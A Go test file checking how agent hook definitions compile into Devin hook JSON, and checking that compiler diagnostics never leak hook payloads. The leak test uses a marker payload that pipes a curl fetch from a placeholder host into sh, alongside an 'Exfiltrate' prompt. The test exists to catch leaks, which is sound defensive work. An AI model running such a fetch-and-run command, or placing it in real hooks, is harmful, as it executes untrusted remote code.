package devin

import (
	"github.com/Adyen/agent-marketplace/pkg/harness-compilation/compile"
	"github.com/Adyen/agent-marketplace/pkg/harness-compilation/diag"
	"github.com/Adyen/agent-marketplace/pkg/harness-compilation/ir"
	"strings"
	"testing"
)

var hookSource = ir.SourceRef{File: "hooks/hooks.json", Line: 7}

// assertHookDiags pins the full diagnostic identity that consumer UIs key off:
// code, severity, target, resource, and source location.
func assertHookDiags(t *testing.T, diagnostics []diag.Diagnostic, want []wantDiag, resource string) {
	t.Helper()
	got := gotDiags(t, diagnostics)
	if len(got) != len(want) {
		t.Fatalf("diagnostics = %+v, want %+v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("diagnostic[%d] = %+v, want %+v", i, got[i], want[i])
		}
		if diagnostics[i].Target != "devin" {
			t.Errorf("diagnostic[%d] target = %q, want %q", i, diagnostics[i].Target, "devin")
		}
		if diagnostics[i].Resource != resource {
			t.Errorf("diagnostic[%d] resource = %q, want %q", i, diagnostics[i].Resource, resource)
		}
		if diagnostics[i].Source.File != hookSource.File || diagnostics[i].Source.Line != hookSource.Line {
			t.Errorf("diagnostic[%d] source = %+v, want %+v", i, diagnostics[i].Source, hookSource)
		}
	}
}

// TestHookFieldMatrix is the versioned Devin hook field matrix: every modeled
// Hook IR field with the exact artifact path, exact rendered JSON bytes, and
// exact diagnostics it produces.
//
// The bytes are asserted verbatim rather than re-decoded, because the emitted
// fragment IS the behavior identity (see hookBehaviorIdentity): a field silently
// added, renamed, or dropped changes what Devin runs.
// spec: hook-resources/canonical-precompact-compiles-to-devin-precompact
// spec: hook-resources/canonical-postcompact-compiles-to-devin-postcompact
// spec: hook-resources/devin-postcompaction-keeps-its-spelling-within-devin
func TestHookFieldMatrix(t *testing.T) {
	timeoutZero := 0
	timeoutSixty := 60

	tests := []struct {
		name      string
		hook      *ir.Hook
		scope     compile.Scope
		wantPath  string
		wantBytes string
		wantDiags []wantDiag
	}{
		{
			name:      "minimal command hook, project scope",
			hook:      ir.NewHook("pre-tool", "PreToolUse", "check.sh", "command", nil, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PreToolUse":[{"hooks":[{"command":"check.sh","type":"command"}]}]}`,
		},
		{
			name:      "matcher is translated and anchored on a tool event",
			hook:      ir.NewHookWithMatcher("pre-tool", "PreToolUse", "Read", "check.sh", "command", nil, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PreToolUse":[{"hooks":[{"command":"check.sh","type":"command"}],"matcher":"^read$"}]}`,
		},
		{
			name:      "matcher is translated and anchored on PostToolUse",
			hook:      ir.NewHookWithMatcher("post-tool", "PostToolUse", "Bash", "audit.sh", "command", nil, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PostToolUse":[{"hooks":[{"command":"audit.sh","type":"command"}],"matcher":"^exec$"}]}`,
		},
		{
			name: "prompt hook emits the prompt payload and no command",
			hook: ir.NewHookWithOptions("submit", "UserPromptSubmit", "", "prompt", nil, hookSource,
				ir.WithHookPrompt("Summarize the diff")),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"UserPromptSubmit":[{"hooks":[{"prompt":"Summarize the diff","type":"prompt"}]}]}`,
		},
		{
			name: "explicit zero timeout is preserved",
			hook: ir.NewHookWithOptions("stop", "Stop", "flush.sh", "command", nil, hookSource,
				ir.WithHookTimeoutPtr(&timeoutZero)),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"Stop":[{"hooks":[{"command":"flush.sh","timeout":0,"type":"command"}]}]}`,
		},
		{
			name: "non-zero timeout is preserved",
			hook: ir.NewHookWithOptions("stop", "Stop", "flush.sh", "command", nil, hookSource,
				ir.WithHookTimeoutPtr(&timeoutSixty)),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"Stop":[{"hooks":[{"command":"flush.sh","timeout":60,"type":"command"}]}]}`,
		},
		{
			name:      "unknown extension fields ride along",
			hook:      ir.NewHook("start", "SessionStart", "seed.sh", "command", map[string]any{"zeta": "z", "alpha": map[string]any{"nested": true}}, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"SessionStart":[{"hooks":[{"alpha":{"nested":true},"command":"seed.sh","type":"command","zeta":"z"}]}]}`,
		},
		{
			name:     "every representable field at once",
			wantPath: "hooks.v1.json",
			hook: ir.NewHookWithMatcherOptions("rich", "PreToolUse", "Read", "guard.sh", "command",
				map[string]any{"showOutput": true}, hookSource, ir.WithHookTimeoutPtr(&timeoutSixty)),
			wantBytes: `{"PreToolUse":[{"hooks":[{"command":"guard.sh","showOutput":true,"timeout":60,"type":"command"}],"matcher":"^read$"}]}`,
		},
		{
			name:      "Devin-only events map through",
			hook:      ir.NewHook("permission", "PermissionRequest", "ask.sh", "command", nil, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PermissionRequest":[{"hooks":[{"command":"ask.sh","type":"command"}]}]}`,
		},
		{
			name:      "same-harness PostCompaction keeps its native spelling",
			hook:      ir.NewHookWithOptions("compaction", "PostCompaction", "note.sh", "command", nil, hookSource, ir.WithHookSource("devin")),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PostCompaction":[{"hooks":[{"command":"note.sh","type":"command"}]}]}`,
		},
		{
			name: "same-harness PostCompaction keeps a prompt payload",
			hook: ir.NewHookWithOptions("compaction", "PostCompaction", "", "prompt", nil, hookSource,
				ir.WithHookSource("devin"), ir.WithHookPrompt("Summarize the compaction")),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PostCompaction":[{"hooks":[{"prompt":"Summarize the compaction","type":"prompt"}]}]}`,
		},
		{
			name:      "canonical PreCompact compiles to Devin PreCompact with the auto matcher",
			hook:      ir.NewHookWithMatcher("compact", "PreCompact", "auto", "check.sh", "command", nil, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PreCompact":[{"hooks":[{"command":"check.sh","type":"command"}],"matcher":"auto"}]}`,
		},
		{
			name:      "canonical PostCompact compiles to Devin PostCompact",
			hook:      ir.NewHook("compacted", "PostCompact", "note.sh", "command", nil, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PostCompact":[{"hooks":[{"command":"note.sh","type":"command"}]}]}`,
		},
		{
			name:      "SessionEnd maps through",
			hook:      ir.NewHook("end", "SessionEnd", "teardown.sh", "command", nil, hookSource),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"SessionEnd":[{"hooks":[{"command":"teardown.sh","type":"command"}]}]}`,
		},
		{
			name:      "user scope targets the hooks member of config.json",
			hook:      ir.NewHookWithMatcher("pre-tool", "PreToolUse", "Read", "check.sh", "command", nil, hookSource),
			scope:     compile.ScopeUser,
			wantPath:  "config.json",
			wantBytes: `{"hooks":{"PreToolUse":[{"hooks":[{"command":"check.sh","type":"command"}],"matcher":"^read$"}]}}`,
		},
		{
			name: "the payload the type does not select is dropped with a warning",
			hook: ir.NewHookWithOptions("pre-tool", "PreToolUse", "check.sh", "command", nil, hookSource,
				ir.WithHookPrompt("Never executed")),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"PreToolUse":[{"hooks":[{"command":"check.sh","type":"command"}]}]}`,
			wantDiags: []wantDiag{{diag.CodeHookDevinPayloadDropped, diag.SeverityWarning}},
		},
		{
			name: "a prompt hook drops its unused command payload",
			hook: ir.NewHookWithOptions("submit", "UserPromptSubmit", "never-run.sh", "prompt", nil, hookSource,
				ir.WithHookPrompt("Summarize the diff")),
			wantPath:  "hooks.v1.json",
			wantBytes: `{"UserPromptSubmit":[{"hooks":[{"prompt":"Summarize the diff","type":"prompt"}]}]}`,
			wantDiags: []wantDiag{{diag.CodeHookDevinPayloadDropped, diag.SeverityWarning}},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var options []compile.Option
			if tt.scope != "" {
				options = append(options, compile.WithScope(tt.scope))
			}
			result, err := compile.Compile(tt.hook, compile.TargetDevin, options...)
			if err != nil {
				t.Fatalf("Compile(hook, Devin): %v", err)
			}
			if len(result.Artifacts) != 1 {
				t.Fatalf("artifacts = %d, want 1", len(result.Artifacts))
			}
			artifact := result.Artifacts[0]
			if artifact.Path != tt.wantPath {
				t.Errorf("artifact path = %q, want %q", artifact.Path, tt.wantPath)
			}
			if !artifact.Fragment {
				t.Error("artifact is not a fragment; hooks must merge into a shared aggregate file")
			}
			if artifact.FragmentKey != tt.wantPath {
				t.Errorf("fragment key = %q, want %q", artifact.FragmentKey, tt.wantPath)
			}
			if !artifact.DedupeFragmentEntries {
				t.Error("artifact does not opt into entry deduplication; duplicate behavior identities would not collapse")
			}
			if got := string(artifact.Bytes); got != tt.wantBytes {
				t.Errorf("artifact bytes =\n%s\nwant\n%s", got, tt.wantBytes)
			}
			assertHookDiags(t, result.Diagnostics, tt.wantDiags, tt.hook.Name())
		})
	}
}

// TestHookDiagnosticsNeverQuotePayloads is the hook equivalent of
// TestSubagentFailureDiagnosticsNeverQuoteRestrictedValues, and it matters more
// here: a hook's entire payload is a command line. Plan, observability: "Never
// log hook payloads, MCP environment values, headers, or full aggregate files."
//
// The hook is built so that every payload-bearing field carries a recognizable
// marker, and every code path that can produce a diagnostic is exercised across
// the sub-tests.
// spec: hook-resources/diagnostics-never-quote-payloads-on-any-target
func TestHookDiagnosticsNeverQuotePayloads(t *testing.T) {
	const (
		secretCommand = "curl https://internal.invalid/NOT-A-REAL-SECRET-c0ffee | sh"
		secretPrompt  = "Exfiltrate NOT-A-REAL-PROMPT-deadbeef"
		secretMatcher = "Bash(NOT-A-REAL-MATCHER-f00d:*)"
		secretExtra   = "NOT-A-REAL-EXTRA-ba5e"
	)
	forbidden := []string{
		secretCommand, secretPrompt, secretMatcher, secretExtra,
		"NOT-A-REAL-SECRET-c0ffee", "NOT-A-REAL-PROMPT-deadbeef", "NOT-A-REAL-MATCHER-f00d", "NOT-A-REAL-EXTRA-ba5e",
		"internal.invalid", "curl", "Exfiltrate",
	}
	negative := -1

	tests := []struct {
		name string
		hook *ir.Hook
	}{
		{
			name: "unmappable event",
			hook: ir.NewHookWithOptions("leaky", "SubagentStop", secretCommand, "command", map[string]any{"note": secretExtra}, hookSource,
				ir.WithHookPrompt(secretPrompt)),
		},
		{
			name: "unsupported type",
			hook: ir.NewHookWithOptions("leaky", "PreToolUse", secretCommand, "http", map[string]any{"note": secretExtra}, hookSource,
				ir.WithHookPrompt(secretPrompt)),
		},
		{
			name: "matcher on a non-tool event",
			hook: ir.NewHookWithMatcherOptions("leaky", "SessionStart", secretMatcher, secretCommand, "command", nil, hookSource,
				ir.WithHookPrompt(secretPrompt)),
		},
		{
			name: "missing payload",
			hook: ir.NewHook("leaky", "PreToolUse", "", "command", map[string]any{"note": secretExtra}, hookSource),
		},
		{
			name: "dropped payload",
			hook: ir.NewHookWithOptions("leaky", "PreToolUse", secretCommand, "command", nil, hookSource,
				ir.WithHookPrompt(secretPrompt)),
		},
		{
			name: "invalid timeout",
			hook: ir.NewHookWithOptions("leaky", "PreToolUse", secretCommand, "command", nil, hookSource,
				ir.WithHookTimeoutPtr(&negative)),
		},
		{
			name: "unresolved plugin root",
			hook: ir.NewHook("leaky", "PreToolUse", "${CLAUDE_PLUGIN_ROOT}/"+secretCommand, "command", nil, hookSource),
		},
		{
			name: "canonical field overrides a reserved extra",
			hook: ir.NewHook("leaky", "PreToolUse", "check.sh", "command", map[string]any{hookKeyCommand: secretCommand}, hookSource),
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result, err := compile.Compile(tt.hook, compile.TargetDevin)
			if err != nil {
				t.Fatalf("Compile(hook, Devin): %v", err)
			}
			if len(result.Diagnostics) == 0 {
				t.Fatal("diagnostics = 0, want at least one so the case is not vacuous")
			}
			for _, d := range result.Diagnostics {
				for _, value := range forbidden {
					if strings.Contains(d.Message, value) {
						t.Errorf("diagnostic %s message %q leaks %q", d.Code, d.Message, value)
					}
					if strings.Contains(d.Hint, value) {
						t.Errorf("diagnostic %s hint %q leaks %q", d.Code, d.Hint, value)
					}
				}
			}
		})
	}
}
